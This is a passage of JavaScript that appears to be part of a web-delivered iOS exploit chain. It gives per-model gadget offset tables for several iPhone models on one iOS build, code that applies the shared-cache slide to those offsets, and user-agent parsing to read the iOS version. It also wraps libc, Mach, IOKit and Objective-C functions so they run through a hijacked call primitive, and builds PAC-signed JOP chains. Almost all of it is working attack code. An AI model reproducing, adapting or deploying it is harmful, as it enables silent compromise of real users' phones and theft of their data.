      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f032150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone16,1_22G100": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23aa0302cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24d051ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x26244f98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed792ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f03a150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone16,2_22G100": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23aa0302cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24d051ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x26244f98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed792ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f03a150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone17,1_22G100": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23aa0302cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c931ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261d2f98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed792ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f03a150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone17,2_22G100": {
      _4_fcalls: 0x1c62b9bf8n,
      _CFObjectCopyProperty: 0x18e436700n,
      add_x22_0x90: 0x23aa0302cn,
      dyld_signPointer_gadget: 0x1a962f0a4n,
      fcall_14_args_write_x8: 0x24c931ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82fa60n,
      jsvm_isNAN_fcall_gadget2: 0x1803b29acn,
      load_x1x3x8: 0x261d2f98cn,
      malloc_restore_0_gadget: 0x18fc3728cn,
      malloc_restore_1_gadget: 0x1ca6e95c8n,
      malloc_restore_2_gadget: 0x1a95fd6c8n,
      malloc_restore_3_gadget: 0x1901c5d34n,
      mov_x0_x22: 0x193fdb8d4n,
      self_loop: 0x18ff78d38n,
      store_x0_x0: 0x1941d89b8n,
      str_x1_x2: 0x1e6966b00n,
      tcall_CRLG: 0x23ed792ecn,
      tcall_CSSG: 0x1ad430c3cn,
      tcall_DG: 0x1e02c73f8n,
      tcall_DSSG: 0x1a9b79b10n,
      tcall_RLG: 0x20dd6e178n,
      tcall_X0LG: 0x21f03a150n,
      transformSurface_gadget: 0x21018cb70n,
      xpac_gadget: 0x1b6424a08n,
   },
   "iPhone17,3_22G100": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c929ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26198798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f032150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone17,4_22G100": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9fb02cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c929ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x26198798cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed712ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd66178n,
      tcall_X0LG: 0x21f032150n,
      transformSurface_gadget: 0x210184b70n,
      xpac_gadget: 0x1b6420a08n,
   },
   "iPhone17,5_22G100": {
      _4_fcalls: 0x1c62b5bf8n,
      _CFObjectCopyProperty: 0x18e432700n,
      add_x22_0x90: 0x23a9f702cn,
      dyld_signPointer_gadget: 0x1a962b0a4n,
      fcall_14_args_write_x8: 0x24c925ea8n,
      jsvm_isNAN_fcall_gadget: 0x19e82ba60n,
      jsvm_isNAN_fcall_gadget2: 0x1803ae9acn,
      load_x1x3x8: 0x2616f598cn,
      malloc_restore_0_gadget: 0x18fc3328cn,
      malloc_restore_1_gadget: 0x1ca6e55c8n,
      malloc_restore_2_gadget: 0x1a95f96c8n,
      malloc_restore_3_gadget: 0x1901c1d34n,
      mov_x0_x22: 0x193fd78d4n,
      self_loop: 0x18ff74d38n,
      store_x0_x0: 0x1941d49b8n,
      str_x1_x2: 0x1e6962b00n,
      tcall_CRLG: 0x23ed6d2ecn,
      tcall_CSSG: 0x1ad42cc3cn,
      tcall_DG: 0x1e02c33f8n,
      tcall_DSSG: 0x1a9b75b10n,
      tcall_RLG: 0x20dd62178n,
      tcall_X0LG: 0x21f02e150n,
      transformSurface_gadget: 0x210180b70n,
      xpac_gadget: 0x1b6420a08n,
   }

};


    LOG("[DIAG] looking up offsets for device_model=" + device_model);
    let offsets_sbx1 = sbx1_offsets[device_model];
    if (!offsets_sbx1) {
      LOG("[!] No offsets for device_model: " + device_model + ", aborting!");
      return;
    }
    LOG("[DIAG] offsets found, applying with shared_cache_slide=" + shared_cache_slide.hex());
    transformSurface_gadget = offsets_sbx1.transformSurface_gadget + shared_cache_slide;
    dyld_signPointer_gadget = offsets_sbx1.dyld_signPointer_gadget + shared_cache_slide;
    malloc_restore_0_gadget = offsets_sbx1.malloc_restore_0_gadget + shared_cache_slide;
    malloc_restore_1_gadget = offsets_sbx1.malloc_restore_1_gadget + shared_cache_slide;
    malloc_restore_2_gadget = offsets_sbx1.malloc_restore_2_gadget + shared_cache_slide;
    malloc_restore_3_gadget = offsets_sbx1.malloc_restore_3_gadget + shared_cache_slide;
    if (offsets_sbx1.set_x19_gadget != undefined) {
      set_x19_gadget = offsets_sbx1.set_x19_gadget + shared_cache_slide;
      set_x30_gadget = offsets_sbx1.set_x30_gadget + shared_cache_slide;
      load_x0_0x0_gadget = offsets_sbx1.load_x0_0x0_gadget + shared_cache_slide;
      load_x0_0x0_gadget_data = offsets_sbx1.load_x0_0x0_gadget_data + shared_cache_slide;
      new_save_x0_gadget = offsets_sbx1.new_save_x0_gadget + shared_cache_slide;
      new_save_x0_gadget_data = offsets_sbx1.new_save_x0_gadget_data + shared_cache_slide;
      isNAN_lr_gadget = offsets_sbx1.isNAN_lr_gadget + shared_cache_slide;
      mov_x8_x0_gadget = offsets_sbx1.mov_x8_x0_gadget + shared_cache_slide;
      leak_surface_address_gadget = offsets_sbx1.leak_surface_address_gadget + shared_cache_slide;
      mov_x0_x8_gadget = offsets_sbx1.mov_x0_x8_gadget + shared_cache_slide;
      save_sp_gadget = offsets_sbx1.save_sp_gadget + shared_cache_slide;
      save_x0_gadget = offsets_sbx1.save_x0_gadget + shared_cache_slide;
      save_x0_gadget_data = offsets_sbx1.save_x0_gadget_data + shared_cache_slide;
      mov_x20_x19_gadget = offsets_sbx1.mov_x20_x19_gadget + shared_cache_slide;
      restore_sp_gadget = offsets_sbx1.restore_sp_gadget + shared_cache_slide;
      xpac_gadget = offsets_sbx1.xpac_gadget + shared_cache_slide;
      restore_sp_gadget_data = offsets_sbx1.restore_sp_gadget_data + shared_cache_slide;
      load_x1_0x30_gadget = offsets_sbx1.load_x1_0x30_gadget + shared_cache_slide;
      load_x1_0x30_gadget_data = offsets_sbx1.load_x1_0x30_gadget_data + shared_cache_slide;
      load_x0_0x18_gadget = offsets_sbx1.load_x0_0x18_gadget + shared_cache_slide;
      load_x0_0x18_gadget_data = offsets_sbx1.load_x0_0x18_gadget_data + shared_cache_slide;
      dyld_objc_patching_gadget = offsets_sbx1.dyld_objc_patching_gadget + shared_cache_slide;
      dyld_patching_noprolog_gadget = offsets_sbx1.dyld_patching_noprolog_gadget + shared_cache_slide;
      set_sp_gadget = offsets_sbx1.set_sp_gadget + shared_cache_slide;
      read_surface_address_gadget = offsets_sbx1.read_surface_address_gadget + shared_cache_slide;
      dyld_patching_dispatcher_gadget = offsets_sbx1.dyld_patching_dispatcher_gadget + shared_cache_slide;
      braaz_x8_gadget = offsets_sbx1.braaz_x8_gadget + shared_cache_slide;
    }
    if (offsets_sbx1.tcall_CRLG != undefined) {
      tcall_CRLG = offsets_sbx1.tcall_CRLG + shared_cache_slide;
      tcall_X0LG = offsets_sbx1.tcall_X0LG + shared_cache_slide;
      tcall_RLG = offsets_sbx1.tcall_RLG + shared_cache_slide;
      tcall_CSSG = offsets_sbx1.tcall_CSSG + shared_cache_slide;
      tcall_DSSG = offsets_sbx1.tcall_DSSG + shared_cache_slide;
      tcall_DG = offsets_sbx1.tcall_DG + shared_cache_slide;
      _CFObjectCopyProperty = offsets_sbx1._CFObjectCopyProperty + shared_cache_slide;
      load_x1x3x8 = offsets_sbx1.load_x1x3x8 + shared_cache_slide;
      fcall_14_args_write_x8 = offsets_sbx1.fcall_14_args_write_x8 + shared_cache_slide;
      _4_fcalls = offsets_sbx1._4_fcalls + shared_cache_slide;
      self_loop = offsets_sbx1.self_loop + shared_cache_slide;
      jsvm_isNAN_fcall_gadget = offsets_sbx1.jsvm_isNAN_fcall_gadget + shared_cache_slide;
      jsvm_isNAN_fcall_gadget2 = offsets_sbx1.jsvm_isNAN_fcall_gadget2 + shared_cache_slide;
      store_x0_x0 = offsets_sbx1.store_x0_x0 + shared_cache_slide;
      str_x1_x2 = offsets_sbx1.str_x1_x2 + shared_cache_slide;
      mov_x0_x22 = offsets_sbx1.mov_x0_x22 + shared_cache_slide;
      add_x22_0x90 = offsets_sbx1.add_x22_0x90 + shared_cache_slide;
      xpac_gadget = offsets_sbx1.xpac_gadget + shared_cache_slide;
    }
    if (save_x0_gadget == 0n || save_x0_gadget == shared_cache_slide) {
      save_x0_gadget = new_save_x0_gadget;
      save_x0_gadget_data = new_save_x0_gadget_data;
    }
  } else {}
  const ios_version = function () {
    let version = /iPhone OS ([0-9_]+)/g.exec(navigator.userAgent)?.[1];
    if (version) {
      version = version.split('_').map(part => parseInt(part));
      return parseInt(version.join('')).toString(16);
    }
  }();
  function get_ios_version() {
    return ios_version;
  }
  function assert(a, b = "N/A") {
    if (!a) {
      throw new Error(`assert failed: ${b}`);
    }
  }
  function ERROR(a) {
    throw new Error(a);
  }
  function calloc(...args) {
    return gpu_fcall(CALLOC, ...args);
  }
  function realloc(...args) {
    return gpu_fcall(REALLOC, ...args);
  }
  function free(...args) {
    return gpu_fcall(FREE, ...args);
  }
  function confstr(...args) {
    return gpu_fcall(CONFSTR, ...args);
  }
  function access(...args) {
    return gpu_fcall(ACCESS, ...args);
  }
  function mkdir(...args) {
    return gpu_fcall(MKDIR, ...args);
  }
  function strlcat(...args) {
    return gpu_fcall(STRLCAT, ...args);
  }
  function strdup(...args) {
    return gpu_fcall(STRDUP, ...args);
  }
  function strlen(...args) {
    return gpu_fcall(STRLEN, ...args);
  }
  function open(...args) {
    return gpu_fcall(OPEN, ...args);
  }
  function close(...args) {
    return gpu_fcall(CLOSE, ...args);
  }
  function remove(...args) {
    return gpu_fcall(REMOVE, ...args);
  }
  function sync(...args) {
    return gpu_fcall(SYNC, ...args);
  }
  function write(...args) {
    return gpu_fcall(WRITE, ...args);
  }
  function pwrite(...args) {
    return gpu_fcall(PWRITE, ...args);
  }
  function pread(...args) {
    return gpu_fcall(PREAD, ...args);
  }
  function writev(...args) {
    return gpu_fcall(WRITEV, ...args);
  }
  function lseek(...args) {
    return gpu_fcall(LSEEK, ...args);
  }
  function memcpy(...args) {
    return gpu_fcall(MEMCPY, ...args);
  }
  function memset(...args) {
    return gpu_fcall(MEMSET, ...args);
  }
  function memmem(...args) {
    return gpu_fcall(MEMMEM, ...args);
  }
  function usleep(...args) {
    return gpu_fcall(USLEEP, ...args);
  }
  function exit(...args) {
    return gpu_fcall(EXIT, ...args);
  }
  function mach_vm_copy(...args) {
    return gpu_fcall(MACH_VM_COPY, ...args);
  }
  function mach_vm_allocate(...args) {
    return gpu_fcall(MACH_VM_ALLOCATE, ...args);
  }
  function mach_vm_deallocate(...args) {
    return gpu_fcall(MACH_VM_DEALLOCATE, ...args);
  }
  function mach_vm_read(...args) {
    return gpu_fcall(MACH_VM_READ, ...args);
  }
  function mach_vm_map(...args) {
    return gpu_fcall(MACH_VM_MAP, ...args);
  }
  function mach_vm_remap(...args) {
    return gpu_fcall(MACH_VM_REMAP, ...args);
  }
  function mach_make_memory_entry_64(...args) {
    return gpu_fcall(MACH_MAKE_MEMORY_ENTRY_64, ...args);
  }
  function mmap(...args) {
    return gpu_fcall(MMAP, ...args);
  }
  function munmap(...args) {
    return gpu_fcall(MUNMAP, ...args);
  }
  function msync(...args) {
    return gpu_fcall(MSYNC, ...args);
  }
  function mprotect(...args) {
    return gpu_fcall(MPROTECT, ...args);
  }
  function mach_absolute_time(...args) {
    return gpu_fcall(MACH_ABSOLUTE_TIME, ...args);
  }
  function mach_timebase_info(...args) {
    return gpu_fcall(MACH_TIMEBASE_INFO, ...args);
  }
  function bootstrap_look_up(...args) {
    return gpu_fcall(BOOTSTRAP_LOOK_UP, ...args);
  }
  function mach_port_allocate(...args) {
    return gpu_fcall(MACH_PORT_ALLOCATE, ...args);
  }
  function mach_port_mod_refs(...args) {
    return gpu_fcall(MACH_PORT_MOD_REFS, ...args);
  }
  function mach_port_deallocate(...args) {
    return gpu_fcall(MACH_PORT_DEALLOCATE, ...args);
  }
  function mach_port_destroy(...args) {
    return gpu_fcall(MACH_PORT_DESTROY, ...args);
  }
  function mach_port_insert_right(...args) {
    return gpu_fcall(MACH_PORT_INSERT_RIGHT, ...args);
  }
  function mach_msg(...args) {
    return gpu_fcall(MACH_MSG, ...args);
  }
  function mach_msg_send(...args) {
    return gpu_fcall(MACH_MSG_SEND, ...args);
  }
  function pthread_self(...args) {
    return gpu_fcall(PTHREAD_SELF, ...args);
  }
  function pthread_create(...args) {
    return gpu_fcall(PTHREAD_CREATE, ...args);
  }
  function pthread_create_suspended_np(...args) {
    return gpu_fcall(PTHREAD_CREATE_SUSPENDED_NP, ...args);
  }
  function pthread_attr_init(...args) {
    return gpu_fcall(PTHREAD_ATTR_INIT, ...args);
  }
  function pthread_attr_setstacksize(...args) {
    return gpu_fcall(PTHREAD_ATTR_SETSTACKSIZE, ...args);
  }
  function pthread_attr_setstackaddr(...args) {
    return gpu_fcall(PTHREAD_ATTR_SETSTACKADDR, ...args);
  }
  function pthread_mach_thread_np(...args) {
    return gpu_fcall(PTHREAD_MACH_THREAD_NP, ...args);
  }
  function pthread_join(...args) {
    return gpu_fcall(PTHREAD_JOIN, ...args);
  }
  function pthread_yield_np(...args) {
    return gpu_fcall(PTHREAD_YIELD_NP, ...args);
  }
  function thread_suspend(...args) {
    return gpu_fcall(THREAD_SUSPEND, ...args);
  }
  function thread_resume(...args) {
    return gpu_fcall(THREAD_RESUME, ...args);
  }
  function thread_terminate(...args) {
    return gpu_fcall(THREAD_TERMINATE, ...args);
  }
  function pthread_mutex_lock(...args) {
    return gpu_fcall(PTHREAD_MUTEX_LOCK, ...args);
  }
  function pthread_mutex_unlock(...args) {
    return gpu_fcall(PTHREAD_MUTEX_UNLOCK, ...args);
  }
  function ulock_wait(...args) {
    return gpu_fcall(ULOCK_WAIT, ...args);
  }
  function ulock_wake(...args) {
    return gpu_fcall(ULOCK_WAKE, ...args);
  }
  function sysctlbyname(...args) {
    return gpu_fcall(SYSCTLBYNAME, ...args);
  }
  function IOServiceMatching(...args) {
    return gpu_fcall(IOSERVICEMATCHING, ...args);
  }
  function IOServiceGetMatchingService(...args) {
    return gpu_fcall(IOSERVICEGETMATCHINGSERVICE, ...args);
  }
  function IOServiceOpen(...args) {
    return gpu_fcall(IOSERVICEOPEN, ...args);
  }
  function IOServiceClose(...args) {
    return gpu_fcall(IOSERVICECLOSE, ...args);
  }
  function IOConnectCallStructMethod(...args) {
    return gpu_fcall(IOCONNECTCALLSTRUCTMETHOD, ...args);
  }
  function pthread_mutex_init(...args) {
    return gpu_fcall(PTHREAD_MUTEX_INIT, ...args);
  }
  function kIOMainPortDefault() {
    return uread32(func_resolve("kIOMainPortDefault"));
  }
  function lazy_fcall(fname, ...args) {
    let fptr = func_resolve(fname);
    assert(fptr != 0n, `failed to lookup ${fname}`);
    return gpu_fcall(fptr, ...args);
  }
  function mach_task_self() {
    return 0x203n;
  }
  function sel_registerName(cstr) {
    return gpu_fcall(SEL_REGISTERNAME, cstr);
  }
  function objc_getClass(class_name) {
    return gpu_fcall(OBJC_GETCLASS, get_cstring(class_name));
  }
  function objc_alloc(class_obj) {
    return gpu_fcall(OBJC_ALLOC, class_obj);
  }
  function objc_alloc_init(class_obj) {
    return gpu_fcall(OBJC_ALLOC_INIT, class_obj);
  }
  function objc_msgSend(...args) {
    return gpu_fcall(OBJC_MSGSEND, ...args);
  }
  function CFStringCreateWithCString(allocator, cstring, encoding) {
    return gpu_fcall(CFSTRINGCREATEWITHCSTRING, allocator, cstring, encoding);
  }
  function CFDictionaryCreateMutable(allocator, capacity, keyCallBacks, valueCallBacks) {
    return gpu_fcall(CFDICTIONARYCREATEMUTABLE, allocator, capacity, keyCallBacks, valueCallBacks);
  }
  function CFDictionarySetValue(dict, key, value) {
    return gpu_fcall(CFDICTIONARYSETVALUE, dict, key, value);
  }
  function CFNumberCreate(allocator, theType, valuePtr) {
    return gpu_fcall(CFNUMBERCREATE, allocator, theType, valuePtr);
  }
  function IOSurfaceCreate(dict) {
    return gpu_fcall(IOSURFACECREATE, dict);
  }
  function IOSurfaceGetBaseAddress(surface) {
    return gpu_fcall(IOSURFACEGETBASEADDRESS, surface);
  }
  function IOSurfacePrefetchPages(...args) {
    return gpu_fcall(IOSURFACEPREFETCHPAGES, ...args);
  }
  function IOSurfaceGetID(...args) {
    return gpu_fcall(IOSURFACEGETID, ...args);
  }
  function CFRelease(obj) {
    return gpu_fcall(CFRELEASE, obj);
  }
  function CFShow(obj) {
    return gpu_fcall(CFSHOW, obj);
  }
  function create_cfstring(cstring) {
    return CFStringCreateWithCString(kCFAllocatorDefault, cstring, kCFStringEncodingUTF8);
  }
  function object_retainCount(obj) {
    return objc_msgSend(obj, selector_retainCount);
  }
  function object_release(obj) {
    return objc_msgSend(obj, selector_release);
  }
  function objectForKeyedSubscript(obj, cfstr_key) {
    return objc_msgSend(obj, selector_objectForKeyedSubscript, cfstr_key);
  }
  function evaluateScript(obj, jscript) {
    return objc_msgSend(obj, selector_evaluateScript, jscript);
  }
  function methodSignatureForSelector(obj, sel) {
    return objc_msgSend(obj, selector_methodSignatureForSelector, sel);
  }
  function invocationWithMethodSignature(obj, sig) {
    return objc_msgSend(obj, selector_invocationWithMethodSignature, sig);
  }
  function setArgument_atIndex(obj, arg, idx) {
    return objc_msgSend(obj, selector_setArgument_atIndex, arg, idx);
  }
  function initWithTarget_selector_object(obj, target, sel, object) {
    return objc_msgSend(obj, selector_initWithTarget_selector_object, target, sel, object);
  }
  function nsthread_start(obj) {
    return objc_msgSend(obj, selector_start);
  }
  let PAGE_SIZE = 0x4000n;
  let NULL = 0n;
  let MACH_PORT_NULL = 0n;
  let F_OK = 0n;
  let NSEC_PER_USEC = 1000n;
  let NSEC_PER_MSEC = 1000000n;
  let KERN_SUCCESS = 0n;
  let KERN_INVALID_ARGUMENT = 4n;
  let SEEK_SET = 0x0n;
  let O_RDWR = 0x2n;
  let O_CREAT = 0x200n;
  let MS_INVALIDATE = 0x2n;
  let MS_KILLPAGES = 0x4n;
  let MS_DEACTIVATE = 0x8n;
  let MS_SYNC = 0x10n;
  let PROT_NONE = 0n;
  let PROT_READ = 0x1n;
  let PROT_WRITE = 0x2n;
  let VM_PROT_DEFAULT = 0x3n;
  const MAP_MEM_VM_SHARE = 0x400000n;
  let MAP_SHARED = 0x1n;
  let MAP_PRIVATE = 0x2n;
  let MAP_ANON = 0x1000n;
  let VM_FLAGS_FIXED = 0x0n;
  let VM_FLAGS_ANYWHERE = 0x1n;
  let VM_FLAGS_RANDOM_ADDR = 0x8n;
  let VM_FLAGS_OVERWRITE = 0x4000n;
  let VM_INHERIT_NONE = 2n;
  let _CS_DARWIN_USER_TEMP_DIR = 65537n;
  let MAXPATHLEN = 1024n;
  let UL_COMPARE_AND_WAIT = 1n;
  let ULF_WAKE_ALL = 0x100n;
  function uread_bitsize(where, bs) {
    let mask = (0x1n << bs) - 0x1n;
    return uread64(where) & mask;
  }
  function uread32(where) {
    return uread_bitsize(where, 32n);
  }
  function uwrite_bitsize(where, what, bs) {
    let mask = (0x1n << bs) - 0x1n;
    let new_what = uread64(where) & ~mask | what & mask;
    uwrite64(where, new_what);
  }
  let UINT64_BITSIZE = 0x8n * 0x8n;
  let UINT32_BITSIZE = 0x8n * 0x4n;
  let UINT16_BITSIZE = 0x8n * 0x2n;
  let UINT8_BITSIZE = 0x8n * 0x1n;
  function struct_field_set(struct, buf, field, val) {
    let bit_size = struct[field][0];
    let offset = struct[field][1];
    uwrite_bitsize(buf + offset, val, bit_size);
  }
  function struct_field_get(struct, buf, field) {
    let bit_size = struct[field][0];
    let offset = struct[field][1];
    return uread_bitsize(buf + offset, bit_size);
  }
  function get_field_addr(struct, buf, field) {
    return buf + struct[field][1];
  }
  function trunc_page(x) {
    return x & 0xffffffffffffc000n;
  }
  function new_uint64_t(val = 0n) {
    let buf = calloc(1n, 8n);
    uwrite64(buf, val);
    return buf;
  }
  function setup_fcall_jopchain() {
    let save_sp_args = calloc(1n, PAGE_SIZE);
    let set_sp_stack_ptr = new_uint64_t();
    mach_vm_allocate(mach_task_self(), set_sp_stack_ptr, PAGE_SIZE * 0x20n, VM_FLAGS_ANYWHERE);
    let new_thread_set_sp_stack = uread64(set_sp_stack_ptr);
    new_thread_set_sp_stack += PAGE_SIZE * 0x10n;
    uwrite64(save_sp_args + 0x0n, new_thread_set_sp_stack);
    uwrite64(save_sp_args + 0x8n, pacia(set_sp_gadget, 0x720fn));
    uwrite64(save_sp_args + 0x10n, pacia(set_all_registers_gadget, 0n));
    let new_thread_dyld_patching_args = calloc(1n, PAGE_SIZE);
    uwrite64(new_thread_dyld_patching_args + 0x108n, save_sp_args);
    uwrite64(new_thread_dyld_patching_args + 0x110n, 1n);
    uwrite64(new_thread_dyld_patching_args + 0x2a0n, pacia(save_sp_gadget, 0n));
    return {
      "save_sp_args": save_sp_args,
      "set_sp_stack": new_thread_set_sp_stack,
      "dyld_patching_args": new_thread_dyld_patching_args
    };
  }
  function setup_dyld_patching_fcall(pc, x0, x1, x2, x3) {
    let args = calloc(1n, 0x100n);
    uwrite64(args + 0x00n, x0);
    uwrite64(args + 0x08n, x1);
    uwrite64(args + 0x10n, x2);
    uwrite64(args + 0x18n, x3);
    let dyld_patching_args = calloc(1n, PAGE_SIZE);
    LOG(`dyld_patching_args: ${dyld_patching_args.hex()}`);
    uwrite64(dyld_patching_args + 0x8n, dyld_patching_args);
    uwrite64(dyld_patching_args + 0x108n, args);
    uwrite64(dyld_patching_args + 0x110n, 0n);
    uwrite64(dyld_patching_args + 0x2a0n, pacia(xpac(pc), 0n));
    return dyld_patching_args;
  }
  let PTHREAD_SELF = func_resolve("pthread_self");
  let SYSLOG = func_resolve("syslog");
  let PUTS = func_resolve("puts");
  let DLOPEN = func_resolve("dlopen");
  let PTHREAD_GETSPECIFIC = func_resolve("pthread_getspecific");
  let CALLOC = func_resolve("calloc");
  let REALLOC = func_resolve("realloc");
  let FREE = func_resolve("free");
  let CONFSTR = func_resolve("confstr");
  let ACCESS = func_resolve("access");
  let MKDIR = func_resolve("mkdir");
  let STRLCAT = func_resolve("strlcat");
  let STRDUP = func_resolve("strdup");
  let STRLEN = func_resolve("strlen");
  let OPEN = func_resolve("open");
  let CLOSE = func_resolve("close");
  let REMOVE = func_resolve("remove");
  let SYNC = func_resolve("sync");
  let WRITE = func_resolve("write");
  let PWRITE = func_resolve("pwrite");
  let PREAD = func_resolve("pread");
  let WRITEV = func_resolve("writev");
  let LSEEK = func_resolve("lseek");
  let MEMCPY = func_resolve("memcpy");
  let MEMSET = func_resolve("memset");
  let MEMMEM = func_resolve("memmem");
  let USLEEP = func_resolve("usleep");
  let EXIT = func_resolve("exit");
  let MACH_VM_COPY = func_resolve("mach_vm_copy");
  let MACH_VM_ALLOCATE = func_resolve("mach_vm_allocate");
  let MACH_VM_DEALLOCATE = func_resolve("mach_vm_deallocate");
  let MACH_VM_READ = func_resolve("mach_vm_read");
  let MACH_VM_MAP = func_resolve("mach_vm_map");
  let MACH_VM_REMAP = func_resolve("mach_vm_remap");
  let MACH_MAKE_MEMORY_ENTRY_64 = func_resolve("mach_make_memory_entry_64");
  let MMAP = func_resolve("mmap");
  let MUNMAP = func_resolve("munmap");
  let MSYNC = func_resolve("msync");
  let MPROTECT = func_resolve("mprotect");
  let MACH_ABSOLUTE_TIME = func_resolve("mach_absolute_time");
  let MACH_TIMEBASE_INFO = func_resolve("mach_timebase_info");
  let BOOTSTRAP_LOOK_UP = func_resolve("bootstrap_look_up");
  let MACH_PORT_ALLOCATE = func_resolve("mach_port_allocate");
  let MACH_PORT_MOD_REFS = func_resolve("mach_port_mod_refs");
  let MACH_PORT_DEALLOCATE = func_resolve("mach_port_deallocate");
  let MACH_PORT_DESTROY = func_resolve("mach_port_destroy");
  let MACH_PORT_INSERT_RIGHT = func_resolve("mach_port_insert_right");
  let MACH_MSG = func_resolve("mach_msg");
  let MACH_MSG_SEND = func_resolve("mach_msg_send");
  let PTHREAD_CREATE = func_resolve("pthread_create");
  let PTHREAD_CREATE_SUSPENDED_NP = func_resolve("pthread_create_suspended_np");
  let PTHREAD_ATTR_INIT = func_resolve("pthread_attr_init");
  let PTHREAD_ATTR_SETSTACKSIZE = func_resolve("pthread_attr_setstacksize");
  let PTHREAD_ATTR_SETSTACKADDR = func_resolve("pthread_attr_setstackaddr");
  let PTHREAD_MACH_THREAD_NP = func_resolve("pthread_mach_thread_np");
  let PTHREAD_JOIN = func_resolve("pthread_join");
  let PTHREAD_YIELD_NP = func_resolve("pthread_yield_np");
  let THREAD_SUSPEND = func_resolve("thread_suspend");
  let THREAD_RESUME = func_resolve("thread_resume");
  let THREAD_TERMINATE = func_resolve("thread_terminate");
